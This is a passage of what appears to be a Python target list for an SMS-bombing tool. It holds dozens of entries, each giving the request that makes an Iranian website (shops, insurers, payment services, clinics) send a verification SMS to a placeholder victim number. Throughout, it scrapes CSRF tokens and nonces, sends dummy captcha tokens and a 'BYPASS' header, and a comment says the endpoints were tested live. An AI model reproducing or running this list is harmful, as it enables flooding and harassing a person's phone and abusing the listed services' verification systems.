                 '"sessionId":"3f1a1c56-7c1e-4b1a-9a1f-2d1c1b1a1c56"}',
                 "X-Creation-Tags": '{"client":"customer-charsou",'
                 '"os":"i os","uri":"%2Faccounts%2Flogin",'
                 '"fullPath":"https%3A%2F%2Fbasalam.com%2Faccounts'
                 '%2Flogin","device":"mobile","app":"web"}'},
                payload={"mobile": "{local}", "client_id": "11",
                         "login_by_backup_mobile": False}),
        ],
        "call": [],
    },
    {
        "id": "flytoday",
        "name": "فلای‌تودی",
        "remote": "FlyToday",
        "sms": [
            req("POST", "https://api.flytoday.ir/V4/User/Login",
                {**JSON, "Origin": "https://www.flytoday.ir",
                 "Referer": "https://www.flytoday.ir/sign-in"},
                payload={"userName": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "lastsecond",
        "name": "لست‌سکند",
        "remote": "LastSecond",
        "sms": [
            req("POST", "https://api.lastsecond.ir/auth/login/token",
                {**JSON, "Origin": "https://www.lastsecond.ir",
                 "Referer": "https://www.lastsecond.ir/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "zarinpal",
        "name": "زرین‌پال",
        "remote": "Zarinpal",
        "sms": [
            {
                "seq": [
                    req("GET", "https://connect.zarinpal.com/login"
                        "?client_id=6&key=5e3b7d17-57bf-4445-aaac-ea4c17296416",
                        {"Accept": "text/html"},
                        extract={
                            "token": 're:name="_token"[^>]*value="([^"]+)"',
                        }),
                    req("POST", "https://connect.zarinpal.com/login"
                        "?client_id=6&key=5e3b7d17-57bf-4445-aaac-ea4c17296416",
                        {**FORM, "Origin": "https://connect.zarinpal.com",
                         "Referer": "https://connect.zarinpal.com/"},
                        data={"_token": "{token}", "username": "{local}",
                              "ref_id": ""}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "nextpay",
        "name": "نکست‌پی",
        "remote": "NextPay",
        "sms": [
            {
                "seq": [
                    req("GET", "https://nextpay.org/nx/auth/check-phone-number",
                        {"Accept": "text/html"},
                        extract={
                            "token": 're:name="_token"[^>]*value="([^"]+)"',
                        }),
                    req("POST", "https://nextpay.org/nx/auth/check-phone-number",
                        {**FORM, "Origin": "https://nextpay.org",
                         "Referer": "https://nextpay.org/"},
                        data={"_token": "{token}",
                              "phone_number": "{local}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "maktabkhooneh",
        "name": "مکتب‌خونه",
        "remote": "Maktabkhooneh",
        "sms": [
            req("POST", "https://maktabkhooneh.org/api/v1/auth"
                "/check-active-user?channel=sms",
                {"Accept": "application/json",
                 "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://maktabkhooneh.org",
                 "Referer": "https://maktabkhooneh.org/signin/"},
                files={"tessera": (None, "{local}"),
                       "channel": (None, "sms")}),
        ],
        "call": [],
    },
    {
        "id": "darmankade",
        "name": "درمانکده",
        "remote": "Darmankade",
        "sms": [
            req("POST", "https://gw.darmankade.com/Account/SendCode",
                {**JSON, "Origin": "https://www.darmankade.com",
                 "Referer": "https://www.darmankade.com/login/"},
                payload={
                    "UserName": "{local}",
                    "invitationCode": "",
                    "UserAgent": "{ua}",
                    "RouterPath": "/login/",
                    "CaptchaToken": "AePsWyPrqV74ei89KcYiXaLwLubFieVvKg",
                }),
        ],
        "call": [],
    },
    {
        "id": "b2n",
        "name": "بینو",
        "remote": "b2n",
        "sms": [
            req("POST", "https://b2n.ir/lib/phone.php",
                {**FORM, "Origin": "https://b2n.ir",
                 "Referer": "https://b2n.ir/"},
                data={"type": "1", "phone": "0{cc}"}),
        ],
        "call": [],
    },
    {
        "id": "faradars",
        "name": "فرادرس",
        "remote": "Faradars",
        "sms": [
            req("POST", "https://faradars.org/api/client/v1/users/devices/otp",
                {**JSON, "Accept-Language": "fa", "platform": "web",
                 "Authorization": "", "Nextjs": "true",
                 "Current-Url": "https://faradars.org/register",
                 "Origin": "https://faradars.org",
                 "Referer": "https://faradars.org/register"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "iranhotelonline",
        "name": "ایران هتل آنلاین",
        "remote": "IranHotelOnline",
        "sms": [
            req("POST", "https://www.iranhotelonline.com/api/mvc/Account"
                "/SendActivationCode",
                {**JSON, "Origin": "https://www.iranhotelonline.com",
                 "Referer": "https://www.iranhotelonline.com/"},
                payload={"Email": "", "Mobile": "{local}",
                         "ActivationWay": 1, "Token": ""}),
        ],
        "call": [],
    },
    {
        "id": "familymovie",
        "name": "فمیلی مووی",
        "remote": "Familymovie",
        "sms": [],
        "call": [],
        "telegram": [
            req("POST", "https://familymovie.tr/api/auth/send-code",
                {**JSON, "Origin": "https://familymovie.tr",
                 "Referer": "https://familymovie.tr/"},
                payload={"usernameOrId": "{local}"}),
        ],
        "whatsapp": [],
    },
    # --- از ریپازیتوری mehdi4430/mehdi (V1PROmax.py)؛ همه زنده تست شدند ---
    {
        "id": "bimehland",
        "name": "بیمه‌لند",
        "remote": "Bimehland",
        "sms": [
            req("POST", "https://bimehland.com/MasterApi/VerifyNumber",
                {**JSON, "Origin": "https://bimehland.com",
                 "Referer": "https://bimehland.com/"},
                payload={"mobile": "{local}", "nCode": None, "sso": ""}),
        ],
        "call": [],
    },
    {
        "id": "bimeparsian",
        "name": "بیمه پارسیان",
        "remote": "Bimeparsian",
        "sms": [
            req("POST", "https://bimeparsian.com/MasterApi/VerifyNumber",
                {**JSON, "Origin": "https://bimeparsian.com",
                 "Referer": "https://bimeparsian.com/"},
                payload={"mobile": "{local}", "nCode": None, "sso": ""}),
        ],
        "call": [],
    },
    {
        "id": "ebimename",
        "name": "ای‌بیمه‌نامه",
        "remote": "Ebimename",
        "sms": [
            req("POST", "https://ebimename.com/MasterApi/VerifyNumber",
                {**JSON, "Origin": "https://ebimename.com",
                 "Referer": "https://ebimename.com/"},
                payload={"mobile": "{local}", "nCode": None, "sso": ""}),
        ],
        "call": [],
    },
    {
        "id": "ibime",
        "name": "آی‌بیمه",
        "remote": "Ibime",
        "sms": [
            req("POST", "https://api.ibime.com/web/v1/account/otp",
                {**JSON, "Origin": "https://ibime.com",
                 "Referer": "https://ibime.com/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "azkivam",
        "name": "ازکی‌وام",
        "remote": "Azkivam",
        "sms": [
            req("POST", "https://api.azkivam.com/auth/login",
                {**JSON, "Origin": "https://azkivam.com",
                 "Referer": "https://azkivam.com/",
                 "x-zrk-cs": "BYPASS"},
                payload={"mobileNumber": "{local}", "source": None}),
        ],
        "call": [],
    },
    {
        "id": "arzunex",
        "name": "ارزونکس",
        "remote": "ArzUnex",
        "sms": [
            req("POST", "https://arzunex.ir/core/api/v2/public/customer"
                "/auth/otp/generate",
                {**JSON, "Origin": "https://arzunex.ir",
                 "Referer": "https://arzunex.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "alldigitall",
        "name": "آل دیجیتال",
        "remote": "AllDigitall",
        "sms": [
            req("POST", "https://api.alldigitall.ir/v1/auth/register"
                "?store_id=0",
                {**JSON, "Origin": "https://alldigitall.ir",
                 "Referer": "https://alldigitall.ir/"},
                payload={"firstname": "کاربر", "lastname": "تست",
                         "mobile": "{local}", "password": "12345678",
                         "password_confirmation": "12345678"}),
        ],
        "call": [],
    },
    {
        "id": "activecleaners",
        "name": "اکتیو کلینرز",
        "remote": "ActiveCleaners",
        "sms": [
            req("POST", "https://uapi.activecleaners.ir/Auth/VerifyUser"
                "/GetVerifycode",
                {**JSON, "Origin": "https://activecleaners.ir",
                 "Referer": "https://activecleaners.ir/"},
                payload={"mobileOrEmail": "{local}",
                         "deviceCode": "ActiveClient", "firstName": "",
                         "lastName": "", "password": ""}),
        ],
        "call": [],
    },
    {
        "id": "twox",
        "name": "تو ایکس",
        "remote": "Twox",
        "sms": [
            req("POST", "https://api.twox.ir/api/accounts/signin"
                "?username={local}&otpKind=1",
                {**JSON, "x-agent-source": "web mobile",
                 "Origin": "https://twox.ir", "Referer": "https://twox.ir/"},
                payload={"token": ""}),
        ],
        "call": [],
    },
    {
        "id": "theshoes",
        "name": "دشوز",
        "remote": "TheShoes",
        "sms": [
            req("POST", "https://theshoes.ir/api/v1/sessions/login_request",
                {**JSON, "Origin": "https://theshoes.ir",
                 "Referer": "https://theshoes.ir/"},
                payload={"mobile_phone": "{local}",
                         "recaptcha_token": "dummy_token"}),
        ],
        "call": [],
    },
    {
        "id": "sarmayex",
        "name": "سرمایه‌کس",
        "remote": "Sarmayex",
        "sms": [
            req("GET", "https://api.sarmayex.com/api/v2/otp",
                {"Client-Type": "pwa", "Origin": "https://sarmayex.com",
                 "Referer": "https://sarmayex.com/",
                 "Accept": "application/json"},
                params={"receiver": "{local}", "otp_type": "SMS",
                        "otp_section": "REGISTER"}),
        ],
        "call": [],
    },
    {
        "id": "riiha",
        "name": "ریحا",
        "remote": "Riiha",
        "sms": [
            req("POST", "https://www.riiha.ir/api/v1.0/authenticate",
                {**JSON, "Origin": "https://www.riiha.ir",
                 "Referer": "https://www.riiha.ir/"},
                payload={"mobile": "{local}", "mobile_code": "",
                         "type": "mobile"}),
        ],
        "call": [],
    },
    {
        "id": "raheeno",
        "name": "رهینو",
        "remote": "Raheeno",
        "sms": [
            req("POST", "https://www.raheeno.com/account/SendOneCodeSms",
                {**JSON, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://www.raheeno.com",
                 "Referer": "https://www.raheeno.com/"},
                payload={"Mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "ompfinex",
        "name": "ام‌پی‌فینکس",
        "remote": "Ompfinex",
        "sms": [
            req("POST", "https://api.ompfinex.com/v2/user/sign-up",
                {**JSON, "Origin": "https://ompfinex.com",
                 "Referer": "https://ompfinex.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "motorbargh",
        "name": "موتور برق",
        "remote": "Motorbargh",
        "sms": [
            req("POST", "https://motorbargh.shop/wp-admin/admin-ajax.php",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://motorbargh.shop",
                 "Referer": "https://motorbargh.shop/"},
                data={"action": "stm_login_register", "type": "mobile",
                      "input": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "masterkala",
        "name": "مسترکالا",
        "remote": "Masterkala",
        "sms": [
            req("POST", "https://masterkala.com/api/2.1.1.0.0/"
                "?route=profile/otp",
                {**JSON, "Origin": "https://masterkala.com",
                 "Referer": "https://masterkala.com/"},
                payload={"type": "sendotp", "phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "karnameh",
        "name": "کارنامه",
        "remote": "Karnameh",
        "sms": [
            req("POST", "https://api-gw.karnameh.com/switch/api/auth"
                "/otp/send/",
                {**JSON, "Origin": "https://karnameh.com",
                 "Referer": "https://karnameh.com/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "plaza",
        "name": "پلازا دیجیتال",
        "remote": "Plaza",
        "sms": [
            req("POST", "https://plazadigital.ir/wp-admin/admin-ajax.php",
                {"Content-Type":
                     "application/x-www-form-urlencoded; charset=UTF-8",
                 "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://plazadigital.ir",
                 "Referer": "https://plazadigital.ir/"},
                data={"type": "goAuth", "action": "plaza_auth_action",
                      "inputs": "username={local}&otp_type=sms"
                                "&plazaterms=yes&security=a73f560285"}),
        ],
        "call": [],
    },
    {
        "id": "malltina",
        "name": "مال‌تینا",
        "remote": "Malltina",
        "sms": [
            req("POST", "https://api.malltina.com/api/v2/register",
                {**JSON, "Origin": "https://malltina.com",
                 "Referer": "https://malltina.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "saalambaba",
        "name": "سالام‌بابا",
        "remote": "Saalambaba",
        "sms": [
            req("POST", "https://saalambaba.com/login?back=my-account",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://saalambaba.com",
                 "Referer": "https://saalambaba.com/"},
                data={"id_customer": "", "back": "", "firstname": "نام",
                      "lastname": "خانوادگی", "action": "register",
                      "username": "{local}", "ajax": "1"}),
        ],
        "call": [],
    },
    {
        "id": "janebi",
        "name": "جانبی",
        "remote": "Janebi",
        "sms": [
            req("POST", "https://janebi.com/signin",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://janebi.com",
                 "Referer": "https://janebi.com/signin"},
                data={"user_mobile": "{local}", "confirm_code": "",
                      "popup": "1", "signin": "1"}),
        ],
        "call": [],
    },
    {
        "id": "sorrad",
        "name": "سراد",
        "remote": "Sorrad",
        "sms": [
            req("POST", "https://sorrad.ir/api/v1/sessions/login_request",
                {**JSON, "Origin": "https://sorrad.ir",
                 "Referer": "https://sorrad.ir/"},
                payload={"mobile_phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "catering",
        "name": "کترینگ کلاسیک",
        "remote": "Catering",
        "sms": [
            req("POST", "https://cateringclassic.com/api/v1/sessions"
                "/login_request",
                {**JSON, "Origin": "https://cateringclassic.com",
                 "Referer": "https://cateringclassic.com/"},
                payload={"mobile_phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "bimeh",
        "name": "بیمه",
        "remote": "Bimeh",
        "sms": [
            {
                "seq": [
                    req("GET", "https://bimeh.com/",
                        {"Accept": "text/html"},
                        extract={
                            "token": 're:token["\']\\s*[:=]\\s*["\']([^"\']+)["\']',
                        }),
                    req("POST", "https://coreapi.bimeh.com/v1/authentication",
                        {**JSON, "Origin": "https://bimeh.com",
                         "Referer": "https://bimeh.com/",
                         "Token": "{token}"},
                        payload={"MobileNumber": "{local}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "padmira",
        "name": "پد میرا",
        "remote": "Padmira",
        "sms": [
            {
                "seq": [
                    req("GET", "https://padmira.ir/",
                        {"Accept": "text/html"},
                        extract={
                            "csrf": 're:csrf-token[^>]*content="([^"]+)"',
                        }),
                    req("POST", "https://padmira.ir/ajax/send_sms_active",
                        {**FORM, "X-CSRF-TOKEN": "{csrf}",
                         "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://padmira.ir",
                         "Referer": "https://padmira.ir/"},
                        data={"mobile": "{local}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "cartesabz",
        "name": "کارت سبز",
        "remote": "CarteSabz",
        "sms": [
            req("POST", "https://cartesabz.net/wp-admin/admin-ajax.php",
                {"Content-Type":
                     "application/x-www-form-urlencoded; charset=UTF-8",
                 "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://cartesabz.net",
                 "Referer": "https://cartesabz.net/"},
                data={"login": "{local}", "method": "sms",
                      "action": "first_login"}),
        ],
        "call": [],
    },
    {
        "id": "attaryalibaba",
        "name": "عطاری علی‌بابا",
        "remote": "AttaryAlibaba",
        "sms": [
            {
                "seq": [
                    req("GET", "https://attaryalibaba.com/my-account/",
                        {"Accept": "text/html"},
                        extract={
                            "sec": 're:security["\']?\\s*[:=]\\s*["\']'
                                   '([a-zA-Z0-9]+)["\']',
                        }),
                    req("POST", "https://attaryalibaba.com/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://attaryalibaba.com",
                         "Referer":
                             "https://attaryalibaba.com/my-account/"},
                        data={"action": "voorodak__submit-username",
                              "username": "{local}", "security": "{sec}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "qeshminora",
        "name": "قشم‌مینورا",
        "remote": "Qeshminora",
        "sms": [
            {
                "seq": [
                    req("GET", "https://qeshminora.com/",
                        {"Accept": "text/html"},
                        extract={
                            "inst": 're:instance_id["\'][^>]{0,80}'
                                    'value="([^"]+)"',
                            "dform": 're:digits_form["\'][^>]{0,80}'
                                     'value="([^"]+)"',
                        }),
                    req("POST", "https://qeshminora.com/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://qeshminora.com",
                         "Referer": "https://qeshminora.com/"},
                        data={"action": "digits_forms_ajax", "type": "login",
                              "sub_action": "sms_otp", "digits": "1",
                              "login_digt_countrycode": "+98",
                              "digits_phone": "{cc}",
                              "instance_id": "{inst}",
                              "digits_form": "{dform}",
                              "container": "digits_protected",
                              "action_type": "phone",
                              "digits_process_register": "1",
                              "rememberme": "1"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "luxirana",
        "name": "لوکسیرانا",
        "remote": "Luxirana",
        "sms": [
            {
                "seq": [
                    req("GET", "https://luxirana.com/lx/?login=true",
                        {"Accept": "text/html"},
                        extract={
                            "inst": 're:instance_id["\'][^>]{0,80}'
                                    'value="([^"]+)"',
                            "dform": 're:digits_form["\'][^>]{0,80}'
                                     'value="([^"]+)"',
                        }),
                    req("POST", "https://luxirana.com/lx/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://luxirana.com",
                         "Referer": "https://luxirana.com/lx/"},
                        data={"action": "digits_forms_ajax", "type": "login",
                              "sub_action": "sms_otp", "digits": "1",
                              "login_digt_countrycode": "+98",
                              "digits_phone": "{cc}",
                              "instance_id": "{inst}",
                              "digits_form": "{dform}",
                              "action_type": "phone",
                              "digits_process_register": "1",
                              "email": "user@example.com",
                              "_wp_http_referer": "/?login=true"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "shiva",
        "name": "شیوا",
        "remote": "Shiva",
        "sms": [
            {
                "seq": [
                    req("GET", "https://shivapsy.ir/",
                        {"Accept": "text/html"},
                        extract={
                            "nonce": 're:nonce["\']?\\s*[:=]\\s*["\']?'
                                     '([a-f0-9]+)',
                        }),
                    req("POST", "https://shivapsy.ir/wp-admin/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://shivapsy.ir",
                         "Referer": "https://shivapsy.ir/"},
                        data={"action": "shik_send_otp", "phone": "{local}",
                              "nonce": "{nonce}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "vakiljo",
        "name": "وکیل‌جو",
        "remote": "Vakiljo",
        "sms": [
            req("POST", "https://vakiljo.ir/api/graphql",
                {**JSON, "Origin": "https://vakiljo.ir",
                 "Referer": "https://vakiljo.ir/"},
                payload={
                    "query": "mutation($mobile:String!)"
                             "{challengeUser(mobile:$mobile){status message}}",
                    "variables": {"mobile": "{local}"},
                }),
        ],
        "call": [],
    },
    {
        "id": "drsaina",
        "name": "دکترساینا",
        "remote": "DrSaina",
        "sms": [
            req("POST", "https://www.drsaina.com/api/v2/authentication"
                "/request-totp",
                {**JSON, "api-supported-versions": "2.0",
                 "Origin": "https://www.drsaina.com",
                 "Referer": "https://www.drsaina.com/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "nobat",
        "name": "نوبت",
        "remote": "Nobat",
        "sms": [
            req("POST", "https://api.nobat.ir/patient/login/phone",
                {**JSON, "Origin": "https://nobat.ir",
                 "Referer": "https://nobat.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "sibapp",
        "name": "سیب‌اپ",
        "remote": "SibApp",
        "sms": [
            req("POST", "https://api.sibapp.net/api/v1/user/register",
                {**JSON, "Origin": "https://sibapp.com",
                 "Referer": "https://sibapp.com/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "doctoreto",
        "name": "دکترتو",
        "remote": "Doctoreto",
        "sms": [
            req("POST", "https://api.doctoreto.com/api/web/patient/v1"
                "/accounts/register",
                {**JSON, "app-version": "2.0.0",
                 "Origin": "https://doctoreto.com",
                 "Referer": "https://doctoreto.com/"},
                payload={"mobile": "{cc}", "country_id": 205,
                         "captcha": ""}),
        ],
        "call": [],
    },
    # --- بقیهٔ ریپازیتوری V1PROmax و جست‌وجوی ریپازیتوری‌های دیگر ---
    {
        "id": "t4f",
        "name": "تی‌فور",
        "remote": "T4F",
        "sms": [
            req("POST", "https://www.t4f.ir/api/v1/auth/login",
                {**JSON, "Origin": "https://www.t4f.ir",
                 "Referer": "https://www.t4f.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "f4k",
        "name": "اف‌فور‌کا",
        "remote": "F4K",
        "sms": [
            req("POST", "https://api.f4k.ir/v1/customer/otp",
                {**JSON, "Origin": "https://f4k.ir",
                 "Referer": "https://f4k.ir/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "zarinplus",
        "name": "زرین‌پلاس",
        "remote": "ZarinPlus",
        "sms": [
            req("POST", "https://api.zarinplus.com/user/zarinpal-login",
                {**JSON, "Origin": "https://zarinplus.com",
                 "Referer": "https://zarinplus.com/"},
                payload={"phone_number": "98{cc}"}),
        ],
        "call": [],
    },
    {
        "id": "arvand",
        "name": "اروند گارانتی",
        "remote": "Arvand",
        "sms": [
            req("POST", "https://arvandguarantee.shop/customer/customer"
                "/authCustomer",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://arvandguarantee.shop",
                 "Referer": "https://arvandguarantee.shop/"},
                data={"phoneNumber": "98{cc}", "countryCode": "98",
                      "method": "sms"}),
        ],
        "call": [],
    },
    {
        "id": "qazvinfood",
        "name": "قزوین فود",
        "remote": "QazvinFood",
        "sms": [
            req("POST", "https://api-prod.qazvinfood.com/site/v1/auth"
                "/get-otp",
                {**JSON, "X-App-Source": "web",
                 "Origin": "https://qazvinfood.com",
                 "Referer": "https://qazvinfood.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "dadlisan",
        "name": "دادلیسان",
        "remote": "Dadlisan",
        "sms": [
            req("POST", "https://dadlisan.com/api/customer/member"
                "/register/",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://dadlisan.com",
                 "Referer": "https://dadlisan.com/"},
                data={"email": "{local}", "accept_term": "on"}),
        ],
        "call": [],
    },
    {
        "id": "ravandarman",
        "name": "روان درمان",
        "remote": "Ravandarman",
        "sms": [
            req("POST", "https://papi.ravandarman.com/register/fast",
                {**JSON, "RUN-MODE": "DEBUG",
                 "Origin": "https://ravandarman.com",
                 "Referer": "https://ravandarman.com/"},
                payload={"firstName": "کاربر", "lastName": "گرامی",
                         "gender": 0, "registerField": "tel",
                         "termsAndConditions": True,
                         "tel": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "azno",
        "name": "ازنو",
        "remote": "Azno",
        "sms": [
            req("POST", "https://azno.space/api/Auth/SendOTP",
                {**JSON, "Origin": "https://azno.space",
                 "Referer": "https://azno.space/"},
                params={"phoneNumber": "{local}", "method": "sms"},
                payload={}),
        ],
        "call": [],
    },
    {
        "id": "iticket",
        "name": "آی‌تیکت",
        "remote": "ITicket",
        "sms": [
            req("POST", "https://iticket.ir/login",
                {"Content-Type": "text/plain;charset=UTF-8",
                 "Accept": "text/x-component",
                 "Next-Action":
                     "40fb6f9001783cedf0f8b89df8cdd12ffb3d96088a",
                 "Origin": "https://iticket.ir",
                 "Referer": "https://iticket.ir/"},
                data='[{"mobile":"{local}"}]'),
        ],
        "call": [],
    },
    {
        "id": "milli_gold",
        "name": "میلی گلد",
        "remote": "MilliGold",
        "sms": [
            req("POST", "https://milli.gold/api/v1/public/otp",
                {**JSON, "X-Platform": "PWA", "X-Channel": "MILLI",
                 "X-Client-Version": "1.0.0",
                 "Origin": "https://milli.gold",
                 "Referer": "https://milli.gold/"},
                payload={"mobileNumber": "{intl}",
                         "operation": "REGISTER_USER"}),
        ],
        "call": [],
    },
    {
        "id": "nazarkade",
        "name": "نظرکده",
        "remote": "Nazarkade",
        "sms": [
            {
                "seq": [
                    req("GET", "https://nazarkade.com/",
                        {"Accept": "text/html"},
                        extract={
                            "sec": 're:wc_product_reviews_pro_auth_params'
                                   '[^}]{0,600}nonce["\']?\\s*[:=]\\s*'
                                   '["\']([a-f0-9]+)',
                        }),
                    req("POST", "https://nazarkade.com/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://nazarkade.com",
                         "Referer": "https://nazarkade.com/"},
                        data={"action":
                                  "wc_product_reviews_pro_auth_check_phone",
                              "phone": "{local}",
                              "security": "{sec}",
                              "return_url": "https://nazarkade.com/"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "ravanamooz",
        "name": "روان‌آموز",
        "remote": "Ravanamooz",
        "sms": [
            {
                "seq": [
                    req("GET", "https://ravanamooz.ir/",
                        {"Accept": "text/html"},
                        extract={
                            "nonce": 're:dmLoginConfig[^}]{0,600}'
                                     'nonce["\']?\\s*[:=]\\s*'
                                     '["\']([^"\']+)',
                            "ftoken": 're:dmLoginConfig[^}]{0,600}'
                                       'form_token["\']?\\s*[:=]\\s*'
                                       '["\']([^"\']+)',
                        }),
                    req("POST", "https://ravanamooz.ir/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://ravanamooz.ir",
                         "Referer": "https://ravanamooz.ir/"},
                        data={"action": "dml_send_otp", "nonce": "{nonce}",
                              "phone": "{local}",
                              "form_token": "{ftoken}", "dml_hp": "",
                              "attach": "0"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "bornosmode",
        "name": "برنوس مد",
        "remote": "Bornosmode",
        "sms": [
            req("POST", "https://bornosmode.com/api/auth/check",
                {**JSON, "Origin": "https://bornosmode.com",
                 "Referer": "https://bornosmode.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "yaniperfume",
        "name": "عطریانی",
        "remote": "YaniPerfume",
        "sms": [
            {
                "seq": [
                    req("GET", "https://yaniperfume.com/my-account/",
                        {"Accept": "text/html"},
                        extract={
                            "nonce": 're:account_detection_nonce_field'
                                     '[^>]{0,100}value="([a-f0-9]+)"',
                        }),
                    req("POST", "https://yaniperfume.com/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://yaniperfume.com",
                         "Referer": "https://yaniperfume.com/my-account/"},
                        data={"action": "websima_auth_account_detection",
                              "mobile": "{local}", "iran": "yes",
                              "account_detection_nonce_field": "{nonce}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "cafebazaar",
        "name": "کافه‌بازار",
        "remote": "CafeBazaar",
        "sms": [
            req("POST", "https://api.cafebazaar.ir/rest-v1/process"
                "/GetOtpTokenRequest",
                {**JSON, "Origin": "https://cafebazaar.ir",
                 "Referer": "https://cafebazaar.ir/"},
                payload={
                    "properties": {
                        "language": 2,
                        "clientID": "thoygspdlpa8egk8ayn3ovtho5laran0",
                        "clientVersion": "web",
                        "deviceID": "thoygspdlpa8egk8ayn3ovtho5laran0",
                    },
                    "singleRequest": {
                        "getOtpTokenRequest": {"username": "98{cc}"},
                    },
                }),
        ],
        "call": [],
    },
    {
        "id": "balad",
        "name": "بلد",
        "remote": "Balad",
        "sms": [
            req("POST", "https://account.api.balad.ir/api/web/auth/login/",
                {**JSON, "Origin": "https://balad.ir",
                 "Referer": "https://balad.ir/"},
                payload={"phone_number": "{local}", "os_type": "W"}),
        ],
        "call": [],
    },
    {
        "id": "smsir",
        "name": "sms.ir",
        "remote": "SmsIr",
        "sms": [
            req("POST", "https://appapi.sms.ir/api/app/auth/otp",
                {**JSON, "Origin": "https://sms.ir",
                 "Referer": "https://sms.ir/"},
                payload={"isViaExternalLink": False, "mobile": "{local}",
                         "refCode": None}),
        ],
        "call": [],
    },
    {
        "id": "vitrin",
        "name": "ویترین‌شاپ",
        "remote": "Vitrin",
        "sms": [
            req("POST", "https://www.vitrin.shop/api/v1/user/request_code",
                {**JSON, "Origin": "https://www.vitrin.shop",
                 "Referer": "https://www.vitrin.shop/"},
                payload={"phone_number": "{local}",
                         "forgot_password": False}),
        ],
        "call": [],
    },
    {
        "id": "mohit",
        "name": "مهیت آنلاین",
        "remote": "Mohit",
        "sms": [
            req("POST", "https://api.mohit.online/api/auth/login",
                {**JSON, "Origin": "https://mohit.online",
                 "Referer": "https://mohit.online/"},
                payload={"username": "{local}", "app": "market",
                         "token": ""}),
        ],
        "call": [],
    },
    {
        "id": "nopshop",
        "name": "ناپ‌شاپ",
        "remote": "NopShop",
        "sms": [
            req("GET", "https://nopshop.ir/Customer/ActivationCode",
                {"Accept": "text/html",
                 "Origin": "https://nopshop.ir",
                 "Referer": "https://nopshop.ir/"},
                params={"Username": "{local}", "returnUrl": "/"}),
        ],
        "call": [],
    },
    {
        "id": "chapmatin",
        "name": "چاپ متین",
        "remote": "Chapmatin",
        "sms": [
            {
                "seq": [
                    req("GET", "https://www.chapmatin.com/my-account/",
                        {"Accept": "text/html"},
                        extract={
                            "nonce": 're:dig_mdet\\s*=\\s*\\{[^}]'
                                     '{0,600}nonce\\s*:\\s*["\']'
                                     '([^"\']+)',
                            "inst": 're:name="instance_id"[^>]{0,80}'
                                    'value="([^"]+)"',
                            "dform": 're:name="digits_form"[^>]{0,80}'
                                     'value="([^"]+)"',
                        }),
                    req("POST", "https://www.chapmatin.com/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://www.chapmatin.com",
                         "Referer":
                             "https://www.chapmatin.com/my-account/"},
                        data={"action": "digits_check_mob",
                              "countrycode": "+98",
                              "mobileNo": "{cc}", "csrf": "{nonce}",
                              "login": "1", "digits": "1", "json": "1",
                              "whatsapp": "0", "instance_id": "{inst}",
                              "digits_form": "{dform}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "banimode",
        "name": "بانی‌مد",
        "remote": "Banimode",
        "sms": [
            req("POST", "https://mobapi.banimode.com/api/v2/auth/request",
                {**JSON, "Accept": "*/*",
